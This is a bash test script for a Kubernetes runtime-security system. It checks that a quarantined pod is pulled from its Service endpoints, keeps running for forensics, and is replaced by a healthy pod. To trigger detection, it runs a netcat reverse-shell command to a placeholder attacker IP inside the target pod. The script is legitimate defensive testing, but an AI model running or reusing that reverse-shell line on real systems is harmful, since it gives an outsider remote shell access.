#!/usr/bin/env bash
# ==============================================================================
# ZTRE Service Detach Test (orphan pod decoupling)
#
# Verifies that a quarantined Pod is removed from its Service endpoints, keeps
# running (no restart), is released by its ReplicaSet, and that a replacement Pod
# takes over the Service, so user traffic keeps flowing.
#
# Usage: service_detach_test.sh [deployment] [service]
#        (defaults: vulnerable-web vulnerable-web)
# Output: evidence/service-detach/<timestamp>/{result.json,before.json,after.json}
# ==============================================================================
set -uo pipefail

DEPLOY=${1:-vulnerable-web}
SVC=${2:-vulnerable-web}
NS=ztre-test
ATTACKER_IP=${ATTACKER_IP:-10.91.128.10}
WORKER_IP=${WORKER_IP:-10.91.128.11}
LABEL_WAIT=30

RUN_ID=$(date +%Y%m%d-%H%M%S)
OUT="evidence/service-detach/${RUN_ID}"
mkdir -p "$OUT"
now_ms() { date +%s%3N; }
say() { echo "[$(date -Iseconds)] $*"; }

endpoint_ips() {
    kubectl get endpointslices -n "$NS" -l "kubernetes.io/service-name=${SVC}" -o json \
      | python3 -c 'import json,sys; print(" ".join(sorted(a for s in json.load(sys.stdin)["items"] for e in (s.get("endpoints") or []) if (e.get("conditions") or {}).get("ready", True) for a in e["addresses"])))'
}
nodeport() { kubectl get svc "$SVC" -n "$NS" -o jsonpath='{.spec.ports[0].nodePort}'; }
http_code() {
    local np; np=$(nodeport)
    [ -z "$np" ] && { echo "n/a"; return; }
    curl -s -o /dev/null -w '%{http_code}' --max-time 5 "http://${WORKER_IP}:${np}${HTTP_PATH:-/healthz}" || echo "000"
}

SELECTOR=$(kubectl get svc "$SVC" -n "$NS" -o json | python3 -c 'import json,sys; print(",".join(f"{k}={v}" for k,v in json.load(sys.stdin)["spec"]["selector"].items()))')
kubectl rollout status "deployment/$DEPLOY" -n "$NS" --timeout=120s >/dev/null
POD=$(kubectl get pods -n "$NS" -l "$SELECTOR" --field-selector=status.phase=Running \
      -o jsonpath='{.items[0].metadata.name}')
POD_IP=$(kubectl get pod "$POD" -n "$NS" -o jsonpath='{.status.podIP}')
kubectl get pod "$POD" -n "$NS" -o json > "$OUT/before.json"

EP_BEFORE=$(endpoint_ips)
HTTP_BEFORE=$(http_code)
say "target pod: $POD ($POD_IP), service selector: $SELECTOR"
say "endpoints before: $EP_BEFORE | HTTP before: $HTTP_BEFORE"

T0=$(now_ms)
kubectl exec -n "$NS" "$POD" -- /bin/sh -c "nc ${ATTACKER_IP} 4444 -e /bin/sh" >/dev/null 2>&1

LABEL=""; T_LABEL=0
for _ in $(seq 1 $((LABEL_WAIT * 4))); do
    LABEL=$(kubectl get pod "$POD" -n "$NS" -o jsonpath='{.metadata.labels.ztre/quarantine}' 2>/dev/null)
    [ "$LABEL" = "true" ] && { T_LABEL=$(now_ms); break; }
    sleep 0.25
done
[ "$LABEL" = "true" ] || { say "FAIL: quarantine label not applied within ${LABEL_WAIT}s"; exit 1; }
say "quarantine label observed after $((T_LABEL - T0)) ms"

# Wait for the pod IP to leave the Service endpoints.
T_EP=0
for _ in $(seq 1 120); do
    if ! endpoint_ips | tr ' ' '\n' | grep -qx "$POD_IP"; then T_EP=$(now_ms); break; fi
    sleep 0.25
done

# Wait for a replacement pod to serve the Service.
kubectl rollout status "deployment/$DEPLOY" -n "$NS" --timeout=120s >/dev/null 2>&1
sleep 2
EP_AFTER=$(endpoint_ips)
HTTP_AFTER=$(http_code)
kubectl get pod "$POD" -n "$NS" -o json > "$OUT/after.json"

python3 - "$OUT/before.json" "$OUT/after.json" "$OUT/result.json" <<EOF
import json, sys
before, after = json.load(open(sys.argv[1])), json.load(open(sys.argv[2]))
pod_ip = "${POD_IP}"
ep_before, ep_after = "${EP_BEFORE}".split(), "${EP_AFTER}".split()
status = after["status"]
restarts = status.get("containerStatuses", [{}])[0].get("restartCount")
checks = {
    "quarantine_label": after["metadata"]["labels"].get("ztre/quarantine") == "true",
    "pod_running": status.get("phase") == "Running",
    "zero_restarts": restarts == 0,
    "same_pod_uid": before["metadata"]["uid"] == after["metadata"]["uid"],
    "removed_from_endpoints": pod_ip in ep_before and pod_ip not in ep_after,
    "released_by_replicaset": not after["metadata"].get("ownerReferences"),
    "replacement_serving": len(ep_after) > 0 and pod_ip not in ep_after,
    "original_labels_recorded": "ztre/original-labels" in after["metadata"].get("annotations", {}),
}
result = {
    "run_id": "${RUN_ID}",
    "pod": "${POD}", "pod_ip": pod_ip, "service": "${SVC}",
    "label_latency_ms": ${T_LABEL} - ${T0},
    "endpoint_removal_ms": (${T_EP} - ${T0}) if ${T_EP} else None,
    "endpoints_before": ep_before, "endpoints_after": ep_after,
    "http_before": "${HTTP_BEFORE}", "http_after": "${HTTP_AFTER}",
    "labels_after": after["metadata"]["labels"],
    "original_labels": after["metadata"].get("annotations", {}).get("ztre/original-labels"),
    "restarts": restarts,
    "checks": checks,
    "verdict": "PASS" if all(checks.values()) else "FAIL",
}
json.dump(result, open(sys.argv[3], "w"), indent=2)
print(json.dumps(result, indent=2))
EOF
say "evidence: $OUT (quarantined pod $POD left running for forensics)"
